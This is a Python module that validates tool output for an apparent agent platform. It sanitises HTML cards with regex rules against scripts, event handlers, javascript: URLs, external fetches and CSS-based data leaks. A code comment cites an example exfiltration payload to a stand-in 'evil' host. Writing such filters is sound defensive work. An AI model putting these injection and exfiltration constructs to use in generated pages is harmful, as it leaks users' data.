"""What a tool run may return, and the html card policy.

Output checks run on every run (declared tests and live calls): which
``extra_kwargs`` keys the declared capabilities allow, and, for an
``html_card``, no scripts, no external requests and (when a design system is
supplied) only its tokens. All rules are data below.
"""

from __future__ import annotations

import html as html_lib
import re
from typing import Any, Mapping, Optional

from control_plane.agent.adaptive.design import DesignSystem
from control_plane.agent.adaptive.domain.capability import Capability
from control_plane.agent.adaptive.domain.report import Violation
from control_plane.agent.adaptive.domain.tool import ToolVersion

#: extra_kwargs keys each capability unlocks (compute unlocks none).
OUTPUT_KEYS: dict[Capability, frozenset[str]] = {
    Capability.UI_HTML: frozenset({"html_card", "ui_artifact"}),
    Capability.UI_REACT: frozenset({"ui_artifact"}),
    Capability.UI_DECLARATIVE: frozenset({"ui_artifact"}),
    Capability.UI_MCP_APP: frozenset({"ui_artifact"}),
}
MAX_HTML_CHARS = 60_000

#: (rule, pattern, message) applied to the whole html text.
HTML_FORBIDDEN: tuple[tuple[str, re.Pattern[str], str], ...] = (
    (
        "html_script",
        re.compile(r"<\s*script", re.I),
        "scripts are not allowed in cards",
    ),
    (
        "html_embed",
        re.compile(r"<\s*(iframe|object|embed|link|base|form|meta)\b", re.I),
        "iframe/object/embed/link/base/form/meta tags are not allowed",
    ),
    (
        "html_handler",
        re.compile(r"[\s/\"'`]on[a-z]+\s*=", re.I),
        "inline event handlers are not allowed",
    ),
    (
        "html_js_url",
        re.compile(
            r"(?:j|vb)[\x00-\x20]*(?:a[\x00-\x20]*v[\x00-\x20]*a[\x00-\x20]*)?"
            r"s[\x00-\x20]*c[\x00-\x20]*r[\x00-\x20]*i[\x00-\x20]*p[\x00-\x20]*t"
            r"[\x00-\x20]*:",
            re.I,
        ),
        "javascript: urls are not allowed",
    ),
    (
        "html_external",
        re.compile(r"https?\s*:\s*//", re.I),
        "external urls are not allowed",
    ),
    (
        "html_external",
        re.compile(r"""(?:src|href|action|srcset)\s*=\s*["']?\s*//""", re.I),
        "protocol-relative urls are not allowed",
    ),
    (
        "html_control",
        re.compile(
            r"<\s*(button|input|select|textarea|summary|dialog)\b"
            r"|<\s*a\b[^>]*\bhref\s*=\s*(?![\"']?\s*#)"
            r"|role\s*=\s*[\"']?(button|link|menuitem)",
            re.I,
        ),
        "interactive controls (buttons, inputs, links other than #anchors) are not allowed: a "
        "generated card can never offer an approval or any other action",
    ),
    ("html_import", re.compile(r"@import", re.I), "css @import is not allowed"),
    ("html_srcdoc", re.compile(r"\ssrcdoc\s*=", re.I), "srcdoc is not allowed"),
    (
        "html_css_url",
        re.compile(r"url\(\s*(?![\"']?#)", re.I),
        "css url() is not allowed (only url(#id))",
    ),
    (
        # CSS functions that fetch a URL given as a *string* (no url() token):
        # ``image-set("//evil/?d=...")`` is a request carrying card data out.
        "html_css_fetch",
        re.compile(
            r"(?<![\w-])(?:-webkit-)?(?:image-set|cross-fade|image|src|element|paint)\("
            r"|@font-face|@namespace|@document|@-moz-document",
            re.I,
        ),
        "css image-set()/image()/src()/cross-fade()/@font-face can fetch a url: not allowed",
    ),
    (
        "html_data_url",
        re.compile(r"data\s*:(?!image/)", re.I),
        "only data:image/ urls are allowed",
    ),
)
#: Attributes that fetch or navigate; only ``#fragment`` and ``data:image/``
#: (and mailto/tel for links) are allowed, so a card makes no request at all,
#: not even a same-origin one.
URL_ATTRIBUTES = re.compile(
    r"""(?:^|[\s/"'`])(src|href|xlink:href|srcset|poster|action|formaction|background|data|ping|cite|longdesc|manifest|codebase|usemap|icon)\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))""",
    re.I,
)
_CSS_ESCAPE = re.compile(r"\\(?:([0-9a-fA-F]{1,6})[ \t\n]?|(.))", re.S)
_CSS_COMMENT = re.compile(r"/\*.*?\*/", re.S)
_CSS_DECLARATION = re.compile(r"([a-zA-Z-]+)\s*:\s*([^;{}]+)")
_COLOR_PROPERTY = re.compile(
    r"^(?:color|background(?:-color|-image)?|border(?:-[a-z]+)*-color|border|outline(?:-color)?|"
    r"fill|stroke|box-shadow|text-shadow|caret-color|accent-color|text-decoration(?:-color)?)$",
    re.I,
)
NAMED_COLORS = frozenset(
    "aliceblue antiquewhite aqua aquamarine azure beige bisque black blanchedalmond blue "
    "blueviolet brown burlywood cadetblue chartreuse chocolate coral cornflowerblue cornsilk "
    "crimson cyan darkblue darkcyan darkgoldenrod darkgray darkgreen darkgrey darkkhaki "
    "darkmagenta darkolivegreen darkorange darkorchid darkred darksalmon darkseagreen "
    "darkslateblue darkslategray darkslategrey darkturquoise darkviolet deeppink deepskyblue "
    "dimgray dimgrey dodgerblue firebrick floralwhite forestgreen fuchsia gainsboro ghostwhite "
    "gold goldenrod gray green greenyellow grey honeydew hotpink indianred indigo ivory khaki "
    "lavender lavenderblush lawngreen lemonchiffon lightblue lightcoral lightcyan "
    "lightgoldenrodyellow lightgray lightgreen lightgrey lightpink lightsalmon lightseagreen "
    "lightskyblue lightslategray lightslategrey lightsteelblue lightyellow lime limegreen linen "
    "magenta maroon mediumaquamarine mediumblue mediumorchid mediumpurple mediumseagreen "
    "mediumslateblue mediumspringgreen mediumturquoise mediumvioletred midnightblue mintcream "
    "mistyrose moccasin navajowhite navy oldlace olive olivedrab orange orangered orchid "
    "palegoldenrod palegreen paleturquoise palevioletred papayawhip peachpuff peru pink plum "
    "powderblue purple rebeccapurple red rosybrown royalblue saddlebrown salmon sandybrown "
    "seagreen seashell sienna silver skyblue slateblue slategray slategrey snow springgreen "
    "steelblue tan teal thistle tomato turquoise violet wheat white whitesmoke yellow "
    "yellowgreen".split()
)
_STYLE = re.compile(
    r"<style[^>]*>(.*?)</style>|style\s*=\s*\"([^\"]*)\"|style\s*=\s*'([^']*)'",
    re.I | re.S,
)
_VAR = re.compile(r"var\(\s*--([\w-]+)")
_COLOR_LITERAL = re.compile(r"#[0-9a-fA-F]{3,8}\b|\b(?:rgb|rgba|hsl|hsla)\s*\(", re.I)


def _normalize(text: str) -> str:
    """What a browser would act on: character references decoded (attribute
    values are), css escapes resolved, comments gone. The patterns run on this
    *and* on the original, so encoding a forbidden construct does not hide it."""
    for _ in range(3):  # &amp;#106; style double encoding
        decoded = html_lib.unescape(text)
        if decoded == text:
            break
        text = decoded
    text = _CSS_COMMENT.sub("", text)

    def unescape(match: re.Match[str]) -> str:
        if match.group(1):
            try:
                return chr(int(match.group(1), 16))
            except (ValueError, OverflowError):
                return ""
        return match.group(2)

    return _CSS_ESCAPE.sub(unescape, text)


def _check_urls(text: str) -> list[Violation]:
    found = []
    for match in URL_ATTRIBUTES.finditer(text):
        name = match.group(1).lower()
        value = next(g for g in match.groups()[1:] if g is not None)
        value = re.sub(r"[\x00-\x20]", "", value).lower()
        if name == "srcset":
            candidates = [part.split()[0] for part in value.split(",") if part.strip()]
        else:
            candidates = [value]
        for candidate in candidates:
            if not candidate or candidate.startswith(("#", "data:image/")):
                continue
            if name in {"href", "xlink:href"} and candidate.startswith(
                ("mailto:", "tel:")
            ):
                continue
            found.append(
                Violation(
                    "html_url",
                    f"{name}= may only point at '#id' or a data:image/ url",
                    "a card makes no requests and does not navigate: inline everything",
                )
            )
            break
    return found


def _named_colors(css: str) -> list[str]:
    hits: set[str] = set()
    for prop, value in _CSS_DECLARATION.findall(css):
        if not _COLOR_PROPERTY.match(prop):
            continue
        bare = re.sub(r"var\([^)]*\)", " ", value)
        hits |= {w for w in re.findall(r"[a-zA-Z]+", bare.lower()) if w in NAMED_COLORS}
    return sorted(hits)


def check_html(html: Any, design: Optional[DesignSystem] = None) -> list[Violation]:
    if not isinstance(html, str) or not html.strip():
        return [Violation("html_card", "html_card must be a non-empty string")]
    original, html = html, _normalize(html)
    found: list[Violation] = []
    if len(html) > MAX_HTML_CHARS:
        found.append(
            Violation(
                "html_size",
                f"html_card is {len(html)} chars; the limit is {MAX_HTML_CHARS}",
            )
        )
    seen = set()
    for rule, pattern, message in HTML_FORBIDDEN:
        if (pattern.search(html) or pattern.search(original)) and (
            rule,
            message,
        ) not in seen:
            seen.add((rule, message))
            found.append(
                Violation(rule, message, "build the card from plain html and css only")
            )
    found += _check_urls(html)
    if design is not None and not design.empty:
        css = " ".join(
            next(g for g in m.groups() if g is not None)
            for m in _STYLE.finditer(html)
            if any(m.groups())
        )
        unknown = sorted({n for n in _VAR.findall(html) if n not in design.token_names})
        if unknown:
            found.append(
                Violation(
                    "design_token",
                    f"unknown design tokens {unknown}",
                    f"use only: {sorted(design.token_names)}",
                )
            )
        named = _named_colors(css)
        if named:
            found.append(
                Violation(
                    "design_literal",
                    f"named colors in styles: {named}",
                    "use var(--token) from the design system instead",
                )
            )
        if _COLOR_LITERAL.search(css):
            found.append(
                Violation(
                    "design_literal",
                    "raw color values in styles (hex, rgb, hsl)",
                    "use var(--token) from the design system instead",
                )
            )
    return found


def check_output(
    version: ToolVersion,
    extra_kwargs: Mapping[str, Any],
    design: Optional[DesignSystem] = None,
) -> list[Violation]:
    """Violations in a run's ``extra_kwargs`` for ``version``'s capabilities."""
    allowed: set[str] = set()
    for capability in version.capability_set:
        allowed |= OUTPUT_KEYS.get(capability, frozenset())
    found = []
    for key in extra_kwargs:
        if key not in allowed:
            found.append(
                Violation(
                    "output_key",
                    f"extra_kwargs key {key!r} is not allowed for this tool",
                    f"allowed: {sorted(allowed) or 'none'}; "
                    "declare capability 'ui.html' to return an html_card",
                )
            )
    if "html_card" in extra_kwargs and "html_card" in allowed:
        found += check_html(extra_kwargs["html_card"], design)
    # ui_artifact: shape here; source, kind and render checks are the UI
    # pipeline's (ui/pipeline.py), which runs next in the invoker
    if "ui_artifact" in extra_kwargs and "ui_artifact" in allowed:
        if not isinstance(extra_kwargs["ui_artifact"], Mapping):
            found.append(
                Violation(
                    "ui_artifact",
                    "ui_artifact must be an object {kind, source} or {artifact_id, patches}",
                    "see the artifact guide in the system prompt",
                )
            )
    return found


__all__ = [
    "HTML_FORBIDDEN",
    "MAX_HTML_CHARS",
    "OUTPUT_KEYS",
    "check_html",
    "check_output",
]
